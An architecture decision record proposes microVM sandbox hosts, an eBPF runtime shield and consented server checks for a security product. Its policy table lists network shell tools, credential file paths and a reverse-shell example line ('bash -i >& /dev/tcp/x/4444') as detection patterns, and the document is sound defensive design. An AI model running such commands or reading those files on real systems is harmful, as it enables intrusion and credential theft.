# ADR-024: GateTest Server & Runtime: Firecracker detonation hosts and an eBPF runtime shield

**Status:** PROPOSED, 2026-11-19. Design only; no code, box or agent ships in this PR. Stage 0 is authorized to build on merge (it needs nothing of Craig's). Stages 1 to 5 wait on the steps in section 11.
**Plan item:** GT-F.164 in `docs/plans/build-plan.json`.
**Relates to:** ADR-023 (supply-chain detonation: its Stage 1 box and isolation design are the first consumer of part 1 here), ADR-022 (consented exploit proof: the consent record part 3 reuses, and a second consumer of the sandbox), ADR-021 (rule standing: every verdict class here is a rule with a standing), ADR-017 (threat-intel flywheel: the loop section 7 feeds, not redesigned here), ADR-010 and ADR-013 (untrusted code never beside production secrets; own CI runner, the same egress-wall pattern), ADR-009 (own box, built from git), ADR-007 (secrets stay in GateTest's own vault). Doctrine 1, 2, 3, 6, 15, 16.

## Decision

Three parts, one verdict pipeline.

1. **One isolation primitive: a Firecracker microVM execution layer** on KVM hosts we own. ADR-023 detonation, ADR-022 probes that need a sandbox, and any server check that must execute something unknown use it, and nothing else. Nothing untrusted ever runs on a developer Mac or in a shared-network Docker.
2. **An eBPF runtime shield for Linux servers**, starting on our own boxes. It is **audit-only first**, promoted per policy to enforcement only when a measured precision lower bound is at least 0.95 (Doctrine 16), with a kill switch that works with no network, and a design in which it cannot take production down. **We adopt Tetragon as the kernel engine and write the policies, the verdict mapping and the shipper ourselves** (section 3.5 compares the alternatives).
3. **Continuous server pen-checks**, consented only (ADR-022 proof of control): SSH configuration, firewall exposure, container-escape and privilege-escalation surface, kernel patch age.

All three emit the same record, `verdict.v1`, into the ADR-017 flywheel under the AND gate in section 7. The measure of success is a verdict a security team can act on: *proven*, *clean under stated conditions*, or *not checked*, never a silent pass.

## 1. What is true today (measured 2026-11-19 on the branch base `9d4b1d21`, which contains `origin/main` `9ef8a9441` plus ADR-023; by reading the files named; nothing was run on any box)

| Fact | Evidence |
|---|---|
| No box executes untrusted code today. ADR-013's runner and ADR-023's detonation host are designed, not ordered. ADR-010 stage 4 (a per-scan microVM, GT-3.2) is the stated end state for scans, gated on a compute tier that does not exist | `docs/plans/ADR-010-scanner-isolation.md` line 104 and 113; ADR-013 and ADR-023 status lines |
| ADR-023 chose Firecracker (gVisor as fallback) for detonation and specified its isolation (host tap into a no-route namespace, sinkhole, read-only mirror, no credentials, escape drill), as a dedicated box `gatetest-detonate-1`. This ADR makes that design the shared layer; it does not change it | `docs/plans/ADR-023-supply-chain-detonation.md` section 4 |
| Host hardening already in the repo: auditd rules on identity and trust files (not immutable), nftables egress for scans and for the CI runner, sysctl hardening, fail2ban, SSH drop-in, polkit, needrestart | `ls infra/` shows `auditd`, `nftables`, `ci-runner`, `sysctl`, `fail2ban`, `ssh`; `infra/auditd/gatetest.rules` header |
| No eBPF, Falco, Tetragon or Tracee anywhere in `infra/`, `scripts/` or `src/` | `grep -rn -i "bpf\|falco\|tetragon\|tracee" src scripts infra` finds only unrelated matches (`popular-packages.json`, a `performance.js` word, `verify-host.sh`) |
| The doctrine decides storage and queueing: PostgreSQL 16 on the product's own box, loopback only, no Redis (queue and locks are Postgres), Caddy as the single front door, secrets in GateTest's own vault, platforms kept separate | `CLAUDE.md` DEPLOYMENT DOCTRINE (Data, Reverse proxy, Env) |
| A consent and proof record for active probes exists in design: ADR-022 proof methods are a DNS TXT record or a well-known file only, a signed per-target record, a kill switch re-checked before every request. ADR-022 is proposed, on branch `adr/022-consented-exploit-proof`, not on `main` as of this measurement | `git ls-tree -r merjax/main` has no ADR-022 file; `git show merjax/adr/022-consented-exploit-proof:docs/plans/ADR-022-consented-exploit-proof.md` sections 2.1 to 2.8 |
| Rule standing (Doctrine 16) is published read-only: 0 proven, 42 warning, 71 unproven of 113 rules at Stage 0; enforcement is a Craig decision | `docs/ops/blocking-on-craig.json` item on ADR-021 Stage 1 |
| Patch SLA (Doctrine 15) is measured by `/api/platform-status` `patch`; no check reads a customer server's kernel age | `website/app/api/platform-status/route.ts`; `grep -n -i kernel src/modules/*.js` finds only `kubernetes.js` |
| **Not measured, so unverified:** the kernel version, BTF availability and LSM list of `gatetest-1` and the estate boxes; whether our provider offers bare metal or nested virtualisation at a usable price; Firecracker, Tetragon, Falco and Tracee current licences and release cadence (stated below from memory, to be re-read in the Stage 0 PR before any adoption) | none; Stage 0 measures them (section 4) |

The gap, stated plainly: a web worker on our own box that is compromised and spawns a shell, reads `~/.ssh` or dials out to a stranger produces an audit line at best and a page to nobody. Nothing watches process lineage, and nothing can run a suspicious artifact safely.

## 2. Part 1: the Firecracker microVM execution layer

**Why one primitive.** Three features need to run something we do not trust (a package, a probe payload's target-side effect in a lab, a suspicious server artifact). Three bespoke sandboxes would be three escape surfaces and three drills. One layer, one drill, one image pipeline (Doctrine 4).

**Design (extends ADR-023 section 4; where they differ, ADR-023 wins until amended):**

- **KVM hosts** on our own bare metal, or on VMs only where nested virtualisation is exposed and measured to work. Host OS is a minimal Debian built from git by a bootstrap script in the pattern of `scripts/new-box/bootstrap.sh` and `infra/ci-runner/bootstrap.sh`. Dedicated to the layer: no GateTest, Tallrig or Merjax secret, no database URL, no registry token, no SSH key to anything (ADR-010, ADR-013, ADR-023).
- **The jailer.** Firecracker is always started through its jailer: chroot, new PID and network namespaces, cgroup limits, an unprivileged uid per VM, seccomp filter on the VMM. A VMM started without the jailer is a test failure in the runner.
- **Read-only root images.** The guest root is a read-only block device built reproducibly from a recipe in git (runtimes, canaries, the in-guest recorder, nothing of ours). Input (a package, a file) arrives as a second read-only device with its integrity hash checked first. Output returns on one write-once channel (vsock) as bytes the host parses defensively; the guest never gets a writable disk that survives.
- **Per-VM tap behind nftables.** Each VM gets its own tap in its own network namespace with an nftables ruleset that permits only traffic to the host-side sinkhole. **Egress is sinkholed and recorded, never routed**: DNS answers a controlled address, every TCP/UDP connection lands on a recording listener (name, port, first bytes), nothing is forwarded. The sinkhole is proven truthful by a control (a guest that connects to a known address must appear in the log; if it does not, every verdict from that host is `not checked`).
- **Snapshot and restore for fast boot.** A golden snapshot per image is restored per job (boot in the tens of milliseconds is Firecracker's documented design point; our figure is measured in Stage 2, not assumed). **A restored guest is never reused across jobs**, and snapshots are treated as secrets-bearing: entropy and clock are re-seeded on restore, and a snapshot is rebuilt from the recipe on every image change. This is the one place ADR-023's "no snapshot is reused between jobs" is refined: the golden snapshot (image state before any input) is reusable; no snapshot taken after input is.
- **Resource caps and wall-clock caps** per job; exceeding one yields `not checked: resource cap`, never a pass.
- **Verdict artifacts to our own storage.** A verdict row (small JSON, `verdict.v1`) goes to PostgreSQL; the bulky evidence (trace, sinkhole log) is a content-addressed file on the host's disk, pushed over the existing off-box backup path to our own storage. No object-store service is adopted (section 8). The host pulls jobs and posts verdicts over one outbound channel using a per-job, single-use, expiring token (ADR-023); nothing dials in except the operator's SSH from a pinned address.
- **Hard rule: nothing untrusted runs on a developer Mac or in shared-network Docker.** Not for a quick look, not for a test. Fixtures in the repo are inert text; any real sample is handled only through this layer. Docker on a Mac shares a VM and a network with the developer's credentials and agents, and a container shares its host kernel; both are rejected as isolation. Stage 0 adds a repo test that fails if a script under `scripts/` or `.gluecron/workflows/` invokes a package install or runs a downloaded sample outside the layer's entry point (a segment match, not a substring, Doctrine 5).
- **Escape drill** (ADR-023 section 4) is rerun on every change to the image, kernel, jailer config or network setup, and on a schedule, with zero successes required. It is the precondition for any customer-visible verdict from the layer, whichever feature calls it.

**Consumers.** ADR-023 detonation (first). ADR-022 probes where a probe needs a sandbox: for example confirming a version fingerprint's behaviour against a *lab copy* of a known-vulnerable stack; probes against a customer's own consented site run through ADR-022's own path and are not moved here. Server checks (part 3) that must execute an unknown binary an owner asks us to examine.

## 3. Part 2: the eBPF runtime shield

### 3.1 What it watches and enforces

CO-RE (compile once, run everywhere) eBPF programs, using BTF so one object runs across kernel versions, attached at LSM hooks (enforcement-capable) and tracepoints (observation only). Four policies, each with its own standing:

| Policy | Signal | Hooks (indicative) | Example finding |
|---|---|---|---|
| **P1 process lineage** | A process in an allow-listed service cgroup execs something its parent class must never exec: a web worker (`node` under `gatetest-web.service`) spawning `sh`, `bash`, `curl`, `wget`, `nc` | `sched_process_exec` tracepoint; LSM `bprm_check_security` | `web worker -> /bin/sh` |
| **P2 credential reads** | `open`/`openat` of `~/.ssh/*`, `/etc/shadow`, the vault env files (`/var/lib/gatetest/unit-env/platform.env`, `/opt/gatetest/website/.env.local`), cloud metadata addresses, by any process not on that file's reader allow-list | LSM `file_open`, `security_file_permission` | `postgres` reads `platform.env` |
| **P3 egress allow-list** | `connect` to a destination outside the per-service allow-list (Resend, Stripe, Merjax, the model gateway, the registry mirror, DNS) | LSM `socket_connect`; tracepoint `inet_sock_set_state` | web worker dials an unlisted IPv4 |
| **P4 reverse-shell shape** | A shell whose stdin, stdout and stderr are the same socket (`dup2` of a connected socket onto fds 0-2, then exec of a shell), or `/dev/tcp` redirection | tracepoints `sys_enter_dup2/dup3`, `sched_process_exec`; LSM `socket_connect` | `bash -i >& /dev/tcp/x/4444` |

Every policy keys on identity we can state (cgroup path, binary hash or path, uid), never on a command-line string match alone (Doctrine 5: tokens and segments, not substrings).

### 3.2 Staging (the safety property)

| Mode | What the kernel does | When allowed |
|---|---|---|
| **audit** | Observe and emit an event; never alter a syscall. | From day one of Stage 1 |
| **audit + alert** | Audit, plus a notification to the operator channel for events the policy's standing allows. | After the first week of audit with a reviewed event sample |
| **enforce** | Deny the syscall (LSM returns `-EPERM`) or kill the offending process only, per policy. | **Per policy**, only when its judged precision lower bound is at least 0.95 (Doctrine 16) on at least 30 consecutive days on our own boxes **and** at least 200 judged events, whichever comes later (a decision on engineering merit; recorded here, revisable in the Stage 1 PR once real volumes are known). A policy with too few real events to reach 200 judged events is promoted only if its synthetic positive controls (section 3.3) and its zero-false-positive record both hold, and never to kill. |

Below 0.80 a policy reports `not checked` and stops emitting alerts. Telemetry can demote and never promote (Doctrine 16). `secrets`-class policies (P2) are never demoted below warning by telemetry alone.

### 3.3 Precision method (Doctrine 2 and 3)

- **Control pair per policy:** the real shape that must fire (a synthetic `node -> sh` under the service cgroup; a read of a canary file named like `platform.env`; a connect to a sinkhole address; a harmless reverse-shell shape against a loopback listener) and the nearest legitimate idiom that must stay quiet (the deploy unit invoking `sh` outside the web cgroup; Postgres reading its own data directory; the web worker reaching Resend; `ssh` reading `~/.ssh/known_hosts` in an operator session). Both run in a test harness against the real agent on a lab host or, until a host exists, in a replay against recorded event fixtures.
- **Measured on code we did not write** here means **traffic we did not script**: the production boxes' real days. Judging is by a named reviewer over a sample of every distinct (policy, subject, object) tuple, not a model. The ledger stores `tp`, `fp`, `judged`, and the Wilson lower bound; it is the ADR-021 ledger, a new input.
- **Never judged on our own drills.** Synthetic controls prove the policy can fire; they do not count toward `tp` in the standing figure.

### 3.4 Cannot take production down

1. **Audit is the default and the fallback.** Any error, version skew, map-load failure or userspace crash leaves the kernel in audit (or detached). Policy state that is absent means audit.
2. **Enforcement is a lease.** An enforce entry in the policy map carries an expiry; userspace must refresh it. A dead or hung agent lets every lease lapse to audit within the lease time (default 60 s). Enforcement cannot outlive its supervisor.
3. **Protected set.** PID 1, `systemd*`, `sshd`, the agent itself, the box's front door, `postgres` and the deploy and restore units are never subject to kill actions and are exempt from enforce-mode deny on P1 and P3 by cgroup. An operator can always log in and the box can always restart its own services.
4. **Deny, not kill, by default;** kill only for P4, and only the offending process.
5. **Overhead budget:** the agent must stay within 2 percent of CPU on a production box and add under 5 percent p99 latency to a measured syscall-heavy benchmark, in audit mode, before Stage 2 (Doctrine 14: measure before and after). Over budget, the policy is reverted.
6. **Kill switch, three forms, no network required:** (a) a file `/etc/gatetest/shield.off` read by the agent on every refresh and checked by the lease: present means audit-only everywhere within one lease; (b) `systemctl stop gatetest-shield`, whose `ExecStopPost` detaches or switches the maps to audit; (c) a control-plane flag polled over the outbound channel (convenience, not the only path). The switch is tested monthly in a drill, and the drill is itself recorded.
7. **Fail-open versus fail-closed, per policy, stated:**

| Policy | If the agent or its policy is unavailable | Why |
|---|---|---|
| P1 lineage, P2 credential reads, P3 egress | **Fail-open** (audit; nothing is blocked) | A false block of a legitimate exec, read or call takes production down; the loss is a missed detection, which the heartbeat alert (below) surfaces |
| P4 reverse-shell | **Fail-open** | Same; the signature is narrow but the cost of a wrong kill is a down service |
| Detonation guest network (part 1) | **Fail-closed** (the nftables default is drop) | There the wall is the product: a lapse must not open egress |
| A customer-facing "enforce" mode (Stage 5) | **Fail-open**, configurable to fail-closed only by the customer, per policy, in writing | The customer owns the availability tradeoff |

A missing heartbeat (no event or ping from the agent for 5 minutes) is itself an alert, so fail-open is never silent (Doctrine 1 and 6): the shield reports `not checked` when it is not watching.

### 3.5 Alternatives compared and rejected, honestly

Licences are from memory and are re-read in the Stage 0 PR before adoption; per CLAUDE.md the PR records licence, maintenance check and reason.

| Option | Licence (verify) | Enforcement | What it gives | Verdict |
|---|---|---|---|---|
| **Tetragon** (Cilium project, Isovalent/Cisco) | Userspace Apache-2.0; its eBPF programs GPL-2.0 (kernel requirement) | Yes: in-kernel, via kill/override actions | CO-RE, LSM and tracepoint hooks, `TracingPolicy` as declarative files, runs standalone on a host without Kubernetes, in-kernel filtering (cheap), process ancestry built in | **Adopt as the engine.** Best fit for lineage and enforcement; policies are data we own and test |
| **Falco** (CNCF) | Userspace Apache-2.0; kernel driver/eBPF probe GPL-2.0 or dual | **No**: detection only; response is out-of-band | Mature rule language, large community rules, broad syscall coverage | Rejected as the engine: no in-kernel enforcement, so it cannot reach Stage 4. Its rules remain a *source of ideas*, never shipped code |
| **Tracee** (Aqua) | Userspace Apache-2.0; eBPF GPL-2.0 | Limited (detection first, some response) | Good signature set, Rego/Go signatures | Rejected: smaller enforcement story than Tetragon, overlaps Falco |
| **Build our own** (libbpf C + a Go or Rust loader, e.g. `cilium/ebpf` MIT) | Our code; kernel objects GPL-2.0 | Yes, as designed | Total control, smallest dependency surface | Rejected for Stage 1: we would own the verifier-pass matrix across kernels, map lifecycle and an event schema, for months, to rebuild what Tetragon ships. **Revisit if** Tetragon's maintenance lapses, its policy model blocks a required policy, or the audit shows we use under a fifth of it |
| **auditd + sysmon-style rules only** | Linux, GPL userspace (system package, not shipped) | No | Already partly in `infra/auditd/` | Kept as a second, independent witness and for file-change integrity; cannot see lineage or egress cheaply, cannot enforce |
| **seccomp / AppArmor / SELinux profiles** | kernel | Yes, static | Strong confinement of known services | Complementary hardening for the web unit (not detection); tracked separately, not a substitute for observation |

**Licence note.** eBPF kernel programs must declare a GPL-compatible licence to use most helpers; the kernel objects Tetragon loads are GPL-2.0 for that reason. That is a kernel-side licence on code that runs *in the kernel* and is not linked into our shipped userspace. GateTest's own shipper and policy files carry our licence. No GPL or AGPL **userspace** code is shipped by GateTest; if the shield is ever redistributed to customers (Stage 5), the licence of everything in the package is re-recorded then. A new dependency also needs its maintenance and security check (release cadence, advisories, a pinned and checksummed release) recorded in the Stage 1 PR.

**Recommendation:** Tetragon as engine, GateTest-owned policy files in git, a small GateTest shipper (event stream to `verdict.v1` rows; no Tetragon event schema leaks into our contract, so the engine is replaceable), audit-only on `gatetest-1` first.

## 4. Part 3: continuous server pen-checks (consented only)

**Consent.** Our own boxes are consented by ownership (recorded as such, in the repo). Anyone else's server needs ADR-022 proof of control of the host: a DNS TXT record or a well-known file (an SSH host with no web server proves control by the TXT record on its name). Scope lists hosts and ports; nothing is inferred; a probe to an unlisted address is a bug. Rate limits, budgets, the kill switch and revocation are ADR-022's (sections 2.1, 2.7, 2.8), reused, not copied.

**Two collection paths, stated so neither is mistaken for the other:**

- **Outside-in** (no install): SSH banner, offered algorithms, auth methods (password allowed, root login reachable), host key age; open ports against the declared firewall expectation; exposed admin interfaces; TLS where present. Passive first, then single-connection checks. A port scan beyond the declared list is not performed.
- **Inside-out** (a read-only script the owner runs, or on our own boxes the agent runs): `sshd -T` effective config, `nft list ruleset`/`iptables-save`, the SUID/SGID inventory, file capabilities (`getcap -r`), world-writable and root-owned-cron paths, container runtime socket exposure and privileged containers, `uname -r` and the distribution's pending security updates. Read-only: it changes nothing, and it prints exactly what it will collect before it runs. Customer servers use this path only with the owner's explicit run; we never log in to a customer machine.

**Checks and the verdict each yields (three states, Doctrine 1):**

| Check | Proven when | Not checked when |
|---|---|---|
| SSH configuration | Password authentication, root login or a weak algorithm is *observed enabled* by the handshake or `sshd -T` | The port is filtered, the handshake is blocked, or the owner declined the inside-out run |
| Firewall exposure | A port reachable from outside that the declared policy says is closed | Rate limit or WAF swallowed the probe (then `not checked: blocked`, never `not reproduced`, per ADR-022 section 2.5) |
| Privilege-escalation and container-escape surface | A SUID binary on a known-abusable list, a file capability such as `cap_sys_admin` on a non-system binary, a world-writable path run by root cron, the container runtime socket mounted into a container | Inside-out not run; the container runtime is not present |
| Kernel patch age (Doctrine 15) | The running kernel's version is older than the distribution's current security release by more than the SLA (critical 24 h, others per Doctrine 15) | The distribution's advisory feed was unreachable: reported `not checked`, with the date last known |

These produce findings whose severity and blocking go through ADR-021 standing like any rule. Part 3 is read-only and non-destructive: it never writes to a target and never sends a payload (a probe that would send one belongs to ADR-022 and its own consent and budget).

## 5. One verdict contract and one definition per concept (Doctrine 4)

- **`verdict.v1`:** `{ source: detonation|runtime|server, subject, policy_id, state: proven|clean|not_checked, evidence_ref, conditions, host_id, observed_at, standing }`. ADR-023's `profile.v1` and ADR-022's verdict states map onto it; Stage 0 defines the one schema and one module (`src/core/runtime-verdict.js`) that all three import. A second answer to "what is a verdict" is a bug.
- **Host identity and consent:** one helper resolves "is this host ours or proven" (ADR-022's record plus an `owned` entry), never reimplemented per check.
- **Rule identity:** each policy has a rule id through `src/core/rule-identity.js`, so counts, standing and demotion use the existing machinery.

## 6. Staged execution (each stage its own PR set; none begins in the PR that proposes it)

| Stage | Scope | Needs Craig | Retires |
|---|---|---|---|
| **0 (authorized on merge)** | In the repo only: `verdict.v1` and its module; the four shield policies as Tetragon `TracingPolicy` files plus event-replay fixtures and the control-pair tests; the server-check parsers (offline, over captured `sshd -T`, `nft`, `getcap` output) with control pairs; the guest image recipe and jailer/nftables configs for the microVM layer; the repo test forbidding untrusted execution outside the layer; the build-plan entry; a measurement script that reports kernel, BTF, `CONFIG_BPF_LSM` and the `lsm=` list of a host. Re-read all licences and release dates and record them in the PR. | Nothing | The vague "we will sandbox it somehow" in ADR-010 stage 4 and ADR-023 |
| **1** | Install the shield **in audit-only** on `gatetest-1` (and the estate boxes one at a time) with the policies and the shipper; heartbeat alert; kill-switch drill. Measure overhead budget and start the precision clock. LSM-BPF needs the `bpf` entry in the kernel `lsm=` boot parameter and a reboot; if the kernel lacks `CONFIG_BPF_LSM`, observation still works via tracepoints and P1-P4 enforcement stays blocked until it does. | Yes: run the box bootstrap on `gatetest-1` and the estate boxes; the reboot (accounts and boxes, Boss Rule 1) | The blind spot on our own boxes; auditd as the only witness |
| **2** | The Firecracker host (`gatetest-detonate-1`, shared with ADR-023 Stage 1): bootstrap, jailer, image pipeline, sinkhole, snapshot/restore, escape drill passing, first consumer = ADR-023 detonation. Measure boot and restore times. | Yes: order the KVM host (section 11) | Any need for a second sandbox design |
| **3** | Server pen-checks: own boxes first (inside-out via the agent, outside-in from a separate vantage), then consented customer hosts behind the ADR-022 record. Kernel-age check against our own boxes feeds `/api/platform-status` `patch`. | Only if a paid advisory feed is wanted (not required) | The hand-checked patch SLA |
| **4** | **Enforcement, per policy,** once its lower bound is at least 0.95 as in 3.2; start with the narrowest (P4 kill, P2 deny on the vault files). Each promotion is its own PR citing the ledger. | No (a rule's standing decides; ADR-021 enforcement itself is Craig's decision) | Audit-only as the permanent state |
| **5** | Customer-facing shield: the agent offered for customers' servers, with the customer choosing audit or enforce and fail-open or fail-closed in writing (ADR-016 assurance modes). Re-records licences for what is redistributed. | Yes: price and tier (Boss Rule 2); terms and the product name (Boss Rule 4) | None; it is the product |

Rollback: each stage is reversible by a revert PR plus the kill switch; Stage 1 leaves no enforcement to roll back, and Stage 4 promotions revert by demoting one policy to audit.

## 7. The learning flywheel (references ADR-017; not redesigned here)

Every `verdict.v1` from detonation, runtime and server checks enters the ADR-017 pipeline as an intake item with `origin: runtime/<source>`. The ADR-017 section 6 AND gate applies unchanged: an automated rubric **and** either a deterministic control pair run by the real engine or an explicit human accept. A **scheduled agent proposes** candidate policies and rules from the week's verdicts (for example, a new reverse-shell shape seen in a detonation trace becomes a P4 candidate, a newly abused SUID binary becomes a server-check entry). It writes candidates to the review queue only; it never edits a policy, never promotes a mode and never merges. A human reviewer and the independent review under the merge contract land the change; the corpus (`scripts/real-world-precision.js`) runs on every rule-scope change, and the shipped policy carries `origin:` for lineage so a noisy policy marks its originating candidate `shipped-noisy`. Telemetry may demote and never promote (Doctrine 16).

## 8. Conflicts with the pasted brief, decided on engineering merit

A brief for this work proposed **Redis or Valkey, MinIO or Garage, and Prometheus, Grafana and Loki**. This repo's doctrine already decides the first (no Redis: queue and locks are Postgres) and constrains the others. What this ADR adopts and why:

| Proposed | Decision | Why, and the rule that would need rewriting if adopted |
|---|---|---|
| **Redis / Valkey** (job queue, locks, cache) | **Not adopted.** | The detonation and runtime queues are low-rate (tens per minute at the ADR-023 cap), and Postgres `FOR UPDATE SKIP LOCKED` plus advisory locks already carry the scan queue (`scan_queue`, ADR-001). A second stateful store doubles backup, failure and tenancy surface for no measured need. Adopting it would rewrite the line "No Redis" in `CLAUDE.md` DEPLOYMENT DOCTRINE (Data) and ADR-009, and the stateless-control-plane checklist; it would need its own ADR with a measured Postgres bottleneck first |
| **MinIO / Garage** (object store for artifacts) | **Not adopted for Stage 0 to 3.** | Verdict rows are small JSON in Postgres; bulky evidence is a content-addressed file on the host's disk, moved to our own storage by the existing off-box backup path (ADR-009). Both candidate stores are, to my recollection, AGPL-3.0 (re-read before any use): running an unmodified AGPL service we do not redistribute is not a shipped-code violation, but it is a licence decision CLAUDE.md requires recorded, and a new always-on service on a single-product box. Revisit when artifact volume or retention exceeds what the backup path carries; rule affected then: the ADR-009 box layout |
| **Prometheus / Grafana / Loki** (metrics, dashboards, logs) | **Not adopted.** | Metrics the shield needs (heartbeat, events by policy, overhead) go to `/api/platform-status` and Postgres rows we already chart; logs go to journald with the existing retention; Sentry already handles errors. Grafana and Loki are, to my recollection, AGPL-3.0 (verify); Prometheus is Apache-2.0. A scrape endpoint is a new listener, against "Caddy is the only public listener" unless bound to loopback. If adopted later: rewrite the `/api/platform-status` and one-front-door statements in `CLAUDE.md`, and record the licences |

The brief's *goals* (durable queue, evidence storage, visibility) are met; its *components* are not adopted because nothing measured requires them. A measured bottleneck reopens each in its own ADR.

## 9. Cost (estimates, not measurements; nothing was run or quoted)

- **KVM host:** bare metal or a KVM-exposing instance at a provider; order of magnitude 100 to 300 USD per month per host (unquoted; Stage 2 measures). A second host only for failover or load.
- **Shield on our own boxes:** no new hardware; the cost is engineering and the overhead budget in 3.4.
- **Storage and bandwidth:** negligible at the ADR-023 cap; verdict evidence is kilobytes to a few megabytes per job.
- **Model spend:** none in the hot path; the scheduled proposal agent runs under ADR-017's budget and the daily ceiling.

## 10. Risks

- **A microVM escape.** Firecracker's attack surface is small and its jailer adds namespaces and seccomp, but a VMM bug is possible. Mitigations: dedicated host with no secrets, no reuse of any post-input state, the escape drill, prompt host kernel and Firecracker updates (Doctrine 15 clock).
- **eBPF in the kernel is a privileged, load-bearing component.** A verifier-accepted program can still be wrong. Mitigations: audit-first, leases, protected set, overhead budget, kill switch, one policy promoted at a time.
- **The shield as a target.** If it is compromised it can blind or mislead us. The agent runs with the minimum capability set and its policy files are root-owned and in git; tamper of the agent or its maps is itself a P2/P1 event; the heartbeat makes silence visible.
- **Kernel dependence.** CO-RE needs BTF; LSM-BPF needs a boot parameter. A kernel update can change behaviour; the Stage 0 measurement script is rerun after each kernel change.
- **Precision on thin data.** Some policies will see few real events. The 200-judged-events floor and the rule that thin-data policies never kill are the guard; the alternative (promote on synthetic tests) is rejected.
- **Evasion.** Anything observable can be avoided by a patient attacker: fileless execution, `memfd`, non-exec paths. The verdict says what was seen, never "this host is safe".
- **Part 3 abuse.** Pen-checks pointed at a host we do not own are an attack. The consent record, scope list, rate limits and kill switch are ADR-022's, enforced by the runner, not by policy text.
- **Single point.** One detonation host is one outage; `not checked` is the answer during an outage, and no merge blocks on it.

## 11. Steps that need Craig's hands (Boss Rule 1 and 2; also in `docs/ops/blocking-on-craig.json`)

1. **Order the KVM host** (bare metal, or an instance type with nested virtualisation shown to work) as `gatetest-detonate-1`, shared with ADR-023; type its one-time agent token on the box (keyboard to the box, never through chat); add the pinned operator SSH address. (Account and box.)
2. **Run the shield bootstrap on `gatetest-1` and each estate box** (Stage 1) and the reboot if the kernel `lsm=` parameter needs `bpf`.
3. **Price and tier** for any customer-facing shield or detonation (Stage 5; Boss Rule 2) and terms and naming (Boss Rule 4).
4. Any paid advisory feed (Boss Rule 2), only if wanted.

Everything else, including Stage 0 in full, the policies, the shipper, the image recipe, the drills and the parsers, is built without his hands.

## 12. Rules rewritten

None in this PR. If section 8's alternatives are ever adopted, the rewrite is named there per item; no `CLAUDE.md` or `DOCTRINE.md` line contradicts this design today.

## 13. Testing

Stage 0: control pair per shield policy and per server check, run in the fast suite against recorded fixtures; a replay test proving each policy's fixture fires and its legitimate twin does not; the schema test for `verdict.v1`; the repo test forbidding untrusted execution outside the layer; `tests/doc-truth.test.js` and `tests/build-plan.test.js` stay green. Stage 1 onward: the kill-switch drill, the overhead benchmark, the heartbeat alert test, and the precision ledger. Stage 2: the escape drill and the sinkhole positive control before any customer-visible verdict.
